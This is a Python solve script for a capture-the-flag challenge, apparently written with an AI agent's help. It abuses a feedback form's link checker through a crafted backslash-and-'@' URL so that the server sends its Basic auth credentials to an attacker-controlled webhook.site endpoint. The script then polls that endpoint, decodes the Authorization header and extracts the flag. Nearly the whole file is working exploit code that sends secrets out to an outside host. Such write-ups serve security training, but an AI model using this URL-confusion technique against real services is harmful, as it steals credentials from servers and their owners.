#!/usr/bin/env python3
import base64
import json
import os
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request


REMOTE = os.environ.get(
    "FEEDBACK_REMOTE",
    "http://challs.nusgreyhats.org:33467/api/feedback",
)
WEBHOOK = "https://webhook.site"
FLAG_RE = re.compile(r"grey\{[^}]+\}")


def request(method, url, data=None, headers=None, timeout=10):
    body = None if data is None else data.encode()
    req = urllib.request.Request(url, data=body, headers=headers or {}, method=method)
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return resp.read().decode("utf-8", "replace")


def make_token():
    data = json.loads(request("POST", f"{WEBHOOK}/token"))
    return data["uuid"]


def trigger(token, nonce):
    host = f"{token}.webhook.site"
    payload_url = f"https://{host}\\@feedback.nusgreyhats.org/{nonce}"
    form = urllib.parse.urlencode({"feedback": payload_url})
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    try:
        request("POST", REMOTE, form, headers=headers, timeout=12)
    except urllib.error.HTTPError as exc:
        # A 30x/40x from the UI is not relevant; the side-effect is the link check.
        exc.read()
    return payload_url


def poll(token, nonce, deadline):
    api = f"{WEBHOOK}/token/{token}/requests?sorting=newest"
    while time.time() < deadline:
        data = json.loads(request("GET", api, timeout=10))
        for item in data.get("data", []):
            if nonce not in item.get("url", ""):
                continue
            headers = {k.lower(): v for k, v in item.get("headers", {}).items()}
            auth_values = headers.get("authorization") or []
            for auth in auth_values:
                if not auth.startswith("Basic "):
                    continue
                decoded = base64.b64decode(auth.split(None, 1)[1]).decode(
                    "utf-8", "replace"
                )
                match = FLAG_RE.search(decoded)
                if match:
                    return match.group(0), decoded, item
        time.sleep(1)
    raise TimeoutError("no matching webhook callback with Basic auth")


def main():
    nonce = os.environ.get("SOLVE_NONCE") or f"codex-{int(time.time())}-{secrets.token_hex(4)}"
    token = make_token()
    payload_url = trigger(token, nonce)
    flag, decoded, item = poll(token, nonce, time.time() + 25)
    print(f"nonce={nonce}")
    print(f"payload={payload_url}")
    print(f"callback_url={item.get('url')}")
    print(f"decoded_auth={decoded}")
    print(flag)
    return 0


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except Exception as exc:
        print(f"ERROR: {type(exc).__name__}: {exc}", file=sys.stderr)
        raise SystemExit(1)
